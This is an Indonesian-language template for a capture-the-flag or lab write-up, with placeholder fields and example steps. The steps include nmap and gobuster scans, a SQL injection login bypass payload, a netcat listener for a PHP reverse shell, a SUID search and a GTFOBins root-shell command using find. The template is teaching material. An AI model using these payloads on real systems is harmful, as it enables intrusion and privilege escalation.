# Write-Up: [Nama Room / Mesin Target]

* **Platform:** [TryHackMe / PortSwigger / PicoCTF]
* **Tingkat Kesulitan:** [Easy / Medium]
* **Sistem Operasi:** [Linux / Windows]
* **Tanggal Pengerjaan:** [YYYY-MM-DD]
* **Fokus Teknik:** [Misal: Web Enumeration, SQL Injection, SUID Privilege Escalation]

---

## 1. Ringkasan Eksekutif (Executive Summary)
[Tulis 2-3 kalimat ringkas mengenai celah keamanan utama yang ditemukan pada mesin ini dan bagaimana kamu berhasil mendapatkan akses tertinggi (root/Administrator).]

---

## 2. Reconnaissance & Enumeration (Pengumpulan Informasi)

### Pemindaian Port (Nmap)
Perintah yang dijalankan:
```bash
nmap -sC -sV -oN nmap_scan.txt <TARGET_IP>
```

Hasil temuan port terbuka:

| Port | Layanan | Versi | Catatan / Potensi Celah |
| :--- | :--- | :--- | :--- |
| 22/tcp | SSH | OpenSSH 8.2p1 | Butuh kredensial |
| 80/tcp | HTTP | Apache 2.4.41 | Terdapat halaman login web |

### Web Enumeration (Direktori & Halaman)
Perintah yang dijalankan:
```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```
* Ditemukan direktori tersembunyi: `/admin` dan `/backup.zip`.

---

## 3. Exploitation / Foothold (Mendapatkan Akses Awal)

1. **Analisis Celah:** [Jelaskan kelemahan yang kamu temukan, misalnya: "Pada halaman `/admin`, form login rentan terhadap SQL Injection sederhana."]
2. **Langkah Eksploitasi:**
   * Menggunakan payload: `' OR 1=1 --`
   * Berhasil masuk ke dashboard admin dan menemukan fitur *file upload* tanpa validasi ekstensi.
   * Mengunggah *reverse shell* PHP dan membuka *listener* di mesin lokal:
     ```bash
     nc -lvnp 4444
     ```
3. **Hasil:** Berhasil mendapatkan akses shell sebagai user `www-data`.

---

## 4. Privilege Escalation (Peningkatan Hak Akses ke Root)

1. **Enumerasi Lokal:**
   Menjalankan perintah untuk mencari file dengan izin SUID:
   ```bash
   find / -perm -4000 2>/dev/null
   ```
   Ditemukan binary `/usr/bin/find` memiliki hak akses SUID.

2. **Eksploitasi:**
   Merujuk pada dokumentasi **GTFOBins**, menjalankan perintah berikut untuk mendapatkan shell root:
   ```bash
   /usr/bin/find . -exec /bin/sh -p \; -quit
   ```
3. **Bukti Akses (Flag):**
   * `user.txt`: `[Isi flag atau sensor sebagian jika dipublikasikan]`
   * `root.txt`: `[Isi flag atau sensor sebagian jika dipublikasikan]`

---

## 5. Lessons Learned & Mitigasi (Pelajaran & Cara Perbaikan)
* **Hal baru yang dipelajari:** [Misal: Cara memanfaatkan binary SUID menggunakan GTFOBins.]
* **Jalan buntu yang sempat dicoba:** [Misal: Sempat mencoba brute-force SSH, namun gagal karena port dibatasi.]
* **Rekomendasi Perbaikan (Mitigasi):** [Misal: Menggunakan *prepared statements* untuk mencegah SQL Injection dan mencabut izin SUID pada binary `find`.]
